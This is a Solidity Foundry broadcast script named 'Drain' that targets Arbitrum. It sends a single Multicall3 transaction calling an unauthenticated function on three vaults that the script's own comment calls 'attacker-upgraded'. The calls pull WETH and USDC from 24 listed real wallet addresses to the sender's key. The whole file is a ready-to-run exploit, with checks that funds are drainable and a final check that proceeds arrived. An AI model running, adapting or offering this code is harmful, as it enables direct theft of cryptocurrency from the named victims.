// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// EX-145 broadcast script: single atomic Multicall3 tx calling unauthenticated 0x2998f2d5
// on the 3 value-bearing attacker-upgraded Orange vaults (22 WETH owners + 1 USDC owner
// on 0x708790... + 1 USDC owner on 0xE321...). BOOP dust is skipped (value ~$2.6e-12).
interface Vm {
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function envOr(string calldata name, address defaultValue) external returns (address);
    function parseUint(string calldata value) external pure returns (uint256);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function startBroadcast(address signer) external;
    function stopBroadcast() external;
    function load(address target, bytes32 slot) external view returns (bytes32);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

interface IMulticall3 {
    struct Call3 { address target; bool allowFailure; bytes callData; }
    function aggregate3(Call3[] calldata calls) external payable returns (bytes[] memory returnData);
}

contract Drain {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    bytes32 constant IMPL_SLOT = 0x360894a13BA1A3210667c828492Db98dcA3e2076cc3735a920a3ca505d382bbc;
    address constant IMPL = 0x17c8eA17F174B5fa49D5090933ff28cE2DF10a3c;
    address constant MULTICALL3 = 0xcA11bde05977b3631167028862bE2a173976CA11;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant V_E1B688 = 0xe1B68841E764Cc31be1Eb1e59d156a4ED1217c2C;
    address constant V_708790 = 0x708790D732c5886D56b0cBBEd7b60ABF47848FaA;
    address constant V_E321 = 0xE32132282D181967960928b77236B3c472d5f396;
    bytes4 constant DRAIN = 0x2998f2d5;

    function _start() internal returns (address sender) {
        string memory pkStr = vm.envOr("PRIVATE_KEY", string(""));
        if (bytes(pkStr).length > 0) {
            uint256 pk = vm.parseUint(pkStr);
            sender = vm.addr(pk);
            vm.startBroadcast(pk);
        } else {
            sender = vm.envOr("SENDER", address(0x000000000000000000000000000000000000bEEF));
            vm.startBroadcast(sender);
        }
    }

    function run() external {
        require(block.chainid == 42161, "wrong chain");
        address sender = _start();

        address[3] memory vaults = [V_E1B688, V_708790, V_E321];
        for (uint256 i = 0; i < 3; i++) {
            require(vm.load(vaults[i], IMPL_SLOT) == bytes32(uint256(uint160(IMPL))), "impl changed");
        }

        address[] memory w = new address[](22);
        w[0] = 0xC56Bc1a93909508B0f6e57A32A5C2cC8B4940C08;
        w[1] = 0x15629BD272c3D3B89d9b35E90907e5eF01a7E9f3;
        w[2] = 0xA5bf4eCFC06a909a1b6Be5559618bCcd646aE037;
        w[3] = 0x5176E98194e6485D942c3f29076EC7F3f9dF17d2;
        w[4] = 0x1FC1E160B863bF0A1C16Ad879e6062011748b947;
        w[5] = 0x4AA3de4797f48b1c28773a49B1d4dc021C08eAf4;
        w[6] = 0x95F713F6FB0Bb1863dc998207756CcEC9C216Fb6;
        w[7] = 0x4C2B090B6a66f97F61C5910C1466EE68e280Ca78;
        w[8] = 0xf4451f810a949579FC4f471cD3Ae128E0C54Aa44;
        w[9] = 0xdc6D4899aD9ff5EDc497d15BeE3286EB45f49ca0;
        w[10] = 0xC2a8998fEd21e55376474026058975ddBc590A5d;
        w[11] = 0xc557bA8fB53D87f3089Ae1AA6dE22e48D246729C;
        w[12] = 0x184057E0d07594B8b75E21E6c8FBFD9dE61DD08d;
        w[13] = 0xd31c1cc99178E1b5b48667081fb34Ba9f6B201b3;
        w[14] = 0xd3F4aa06e540FBd28cb6423D1AA538E108E8c4Bd;
        w[15] = 0xa6D2819468DCFffB40aCe63f86fC37b44527A76e;
        w[16] = 0xDC07b0A7fF40fab99285eCE648B7e962D9d8337a;
        w[17] = 0x4E29b73294b32E0Eb3990Ab29Ff5dC9917e224dc;
        w[18] = 0xF3E9Fb3fF57eF6c65C260a7de12c0CFa1a1E3e21;
        w[19] = 0x23BBCAab1De854c6441C9235CE4199a7155e730A;
        w[20] = 0xCCE38E6980DAb09201c5aE81d5f1ef30e1752e8b;
        w[21] = 0x186b12Ceaf08FDE22E32647fcc800e45876F5Bd0;

        address[] memory u708 = new address[](1); u708[0] = 0xDdbEcBd7DaF21857cCe7229964Cdc492e8F94E6a;
        address[] memory u321 = new address[](1); u321[0] = 0x57000E41F13fDc2B7d81bfA533b34406D9BC6E0B;

        uint256 drainable;
        for (uint256 i = 0; i < w.length; i++) {
            uint256 b = IERC20(WETH).balanceOf(w[i]);
            uint256 al = IERC20(WETH).allowance(w[i], V_E1B688);
            drainable += b < al ? b : al;
        }
        require(drainable > 0, "no WETH drainable");
        uint256 usdcDrainable = IERC20(USDC).balanceOf(u708[0]) + IERC20(USDC).balanceOf(u321[0]);
        require(usdcDrainable > 0, "no USDC drainable");

        IMulticall3.Call3[] memory calls = new IMulticall3.Call3[](3);
        calls[0] = IMulticall3.Call3({
            target: V_E1B688,
            allowFailure: false,
            callData: abi.encodeWithSelector(DRAIN, WETH, w, sender, V_E1B688)
        });
        calls[1] = IMulticall3.Call3({
            target: V_708790,
            allowFailure: false,
            callData: abi.encodeWithSelector(DRAIN, USDC, u708, sender, V_708790)
        });
        calls[2] = IMulticall3.Call3({
            target: V_E321,
            allowFailure: false,
            callData: abi.encodeWithSelector(DRAIN, USDC, u321, sender, V_E321)
        });

        IMulticall3(MULTICALL3).aggregate3(calls);
        require(IERC20(WETH).balanceOf(sender) > 0 || IERC20(USDC).balanceOf(sender) > 0, "no proceeds");
        vm.stopBroadcast();
    }
}
